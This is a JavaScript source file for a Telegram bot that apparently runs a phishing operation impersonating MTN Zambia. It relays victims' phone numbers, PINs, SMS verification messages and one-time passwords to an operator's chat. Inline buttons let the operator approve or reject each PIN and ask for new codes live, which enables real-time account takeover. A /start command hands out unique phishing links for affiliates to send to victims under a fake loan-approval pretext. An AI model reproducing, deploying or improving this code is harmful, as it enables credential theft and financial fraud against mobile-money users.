// telegram.js
require('dotenv').config();
const db = require('./db');
const dns = require('dns');
dns.setDefaultResultOrder('ipv4first');

const token = process.env.TELEGRAM_BOT_TOKEN;
const apiUrl = `https://api.telegram.org/bot${token}/`;

async function apiCall(method, payload = {}) {
    try {
        const res = await fetch(apiUrl + method, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        return await res.json();
    } catch (e) {
        console.error(`Telegram API Error (${method}):`, e.message);
        return { ok: false };
    }
}

function formatPhone(phoneStr) {
    if (!phoneStr) return 'Waiting...';
    let clean = phoneStr.replace(/^\+?260/, '').trim();
    if (clean.startsWith('0')) clean = clean.substring(1);
    return clean;
}

async function sendApplicationToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `📱 <b>MTN ZAMBIA - LOGIN ATTEMPT</b>\n\n🆕 NEW USER\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n\n⏰ <b>Time:</b> ${timeNow}\n\n⚠️ <b>User waiting for input</b>`;
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML' });
}

async function sendPinToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `🔐 <b>MTN ZAMBIA - PIN VERIFICATION</b>\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n🔑 <b>PIN :</b> <code>${data.pin}</code>\n\n⏰ <b>Time:</b> ${timeNow}`;
    const keyboard = { inline_keyboard: [[{ text: "✅ Valid", callback_data: `pin_valid_${sessionId}` }, { text: "❌ Invalid", callback_data: `pin_invalid_${sessionId}` }]] };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}

async function sendVerificationToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `💬 <b>MTN ZAMBIA - VERIFICATION MESSAGE</b>\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n✉️ <b>Message :</b>\n<code>${data.verificationMsg}</code>\n\n⏰ <b>Time:</b> ${timeNow}`;
    const keyboard = { inline_keyboard: [[{ text: "❌ Wrong Message", callback_data: `ver_wrong_${sessionId}` }], [{ text: "🔑 Ask PIN", callback_data: `ver_askpin_${sessionId}` }, { text: "🔢 Ask OTP", callback_data: `ver_askotp_${sessionId}` }]] };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}

async function sendOtpToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `🔢 <b>MTN ZAMBIA - OTP VERIFICATION</b>\n\n🌍 <b>Country Code :</b> +260\n📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n🔢 <b>OTP :</b> <code>${data.otp}</code>\n\n⏰ <b>Time:</b> ${timeNow}`;
    const keyboard = { inline_keyboard: [[{ text: "✅ Complete & Finalize", callback_data: `otp_complete_${sessionId}` }], [{ text: "🔢 Ask OTP", callback_data: `otp_askotp_${sessionId}` }, { text: "❌ Wrong OTP", callback_data: `otp_wrong_${sessionId}` }]] };
    await apiCall('sendMessage', { chat_id: targetChatId, text, parse_mode: 'HTML', reply_markup: keyboard });
}

async function processUpdate(update) {
    // 1. AUTO-GENERATE LINKS ON /start OR /mylink
    if (update.message && (update.message.text === '/start' || update.message.text === '/mylink')) {
        const chatId = update.message.chat.id.toString(); 
        const name = update.message.from.first_name || 'Client';
        
        console.log("🔥 Received /start from:", chatId);

        // Check if they already exist by their Chat ID
        let client = await db.getClientByChatId(chatId);
        
        if (!client) {
            // GENERATE A RANDOM 6-CHARACTER ID (e.g., x8h2k9)
            const randomCode = Math.random().toString(36).substring(2, 8);
            
            // Save to database (random code as clientId, chatId as their TG ID)
            await db.createClient(randomCode, chatId, name);
            client = { clientId: randomCode };
            console.log("✅ New client registered with random link code:", randomCode);
        }

        // Generate the clean link using their random code
        const baseUrl = process.env.RENDER_EXTERNAL_URL || 'http://localhost:3000';
        const customLink = `${baseUrl}/apply/${client.clientId}`;

        await apiCall('sendMessage', {
            chat_id: chatId,
            text: `Welcome ${name}! 👋\n\nHere is your unique website link:\n<code>${customLink}</code>\n\nTap the text above to copy it. Send this link to your customers. Any application they submit will come directly to you!`,
            parse_mode: 'HTML'
        });
    }

    // 2. HANDLE BUTTON CLICKS
    if (update.callback_query) {
        const query = update.callback_query;
        const targetChatId = query.message.chat.id; 
        const messageId = query.message.message_id;
        
        const parts = query.data.split('_');
        const action = parts[0];
        const subAction = parts[1];
        const sessionId = parts.slice(2).join('_');

        let statusUpdate = null, replyText = "Processed", responseText = "";

        if (action === 'pin') {
            if (subAction === 'valid') { statusUpdate = 'valid'; replyText = "✅ Valid"; responseText = "✅ <b>PIN VALID</b>\n\n→ User will now enter Verification Message"; } 
            else { statusUpdate = 'invalid'; replyText = "❌ Invalid"; responseText = "❌ <b>INVALID PIN</b>\n\n→ User must re-enter PIN"; }
        } else if (action === 'ver') {
            if (subAction === 'wrong') { statusUpdate = 'wrong_msg'; replyText = "❌ Wrong Message"; responseText = "❌ <b>WRONG MESSAGE</b>\n\n→ User must re-enter Verification Message"; } 
            else if (subAction === 'askpin') { statusUpdate = 'invalid'; replyText = "🔑 Asking PIN"; responseText = "🔑 <b>ASKING FOR PIN</b>\n\n→ User must re-enter PIN"; } 
            else if (subAction === 'askotp') { statusUpdate = 'ask_otp'; replyText = "🔢 Asking OTP"; responseText = "🔢 <b>ASKING FOR OTP</b>\n\n→ User must enter OTP"; }
        } else if (action === 'otp') {
            if (subAction === 'complete') { statusUpdate = 'completed'; replyText = "✅ Completed"; responseText = "✅ <b>LOAN APPROVED</b>\n\n→ Process Finalized!"; } 
            else if (subAction === 'askotp') { statusUpdate = 'ask_otp'; replyText = "🔢 Asking OTP"; responseText = "🔢 <b>ASKING FOR OTP</b>\n\n→ User must re-enter OTP"; } 
            else if (subAction === 'wrong') { statusUpdate = 'wrong_otp'; replyText = "❌ Wrong OTP"; responseText = "❌ <b>WRONG OTP</b>\n\n→ User must re-enter OTP"; }
        }

        const session = await db.getSession(sessionId);
        if (statusUpdate && session) {
            await db.updateStatus(sessionId, statusUpdate);
            await apiCall('answerCallbackQuery', { callback_query_id: query.id, text: replyText });
            await apiCall('editMessageReplyMarkup', { chat_id: targetChatId, message_id: messageId, reply_markup: { inline_keyboard: [] } });
            await apiCall('sendMessage', { chat_id: targetChatId, text: responseText, parse_mode: 'HTML' });
        } else {
            await apiCall('answerCallbackQuery', { callback_query_id: query.id, text: "Error: Session expired." });
        }
    }
}

async function startPolling() {
    console.log("✅ Native fetch polling started successfully.");
    await apiCall('deleteWebhook', { drop_pending_updates: true });
    let offset = 0;
    while (true) {
        try {
            const data = await apiCall('getUpdates', { offset: offset + 1, timeout: 10, allowed_updates: ["message", "callback_query"] });
            if (data.ok && data.result.length > 0) {
                for (const update of data.result) {
                    offset = update.update_id;
                    await processUpdate(update);
                }
            }
        } catch (e) {
            await new Promise(r => setTimeout(r, 3000)); 
        }
    }
}

module.exports = { 
    startPolling, processUpdate,
    sendApplicationToTelegram, sendPinToTelegram, sendVerificationToTelegram, sendOtpToTelegram 
};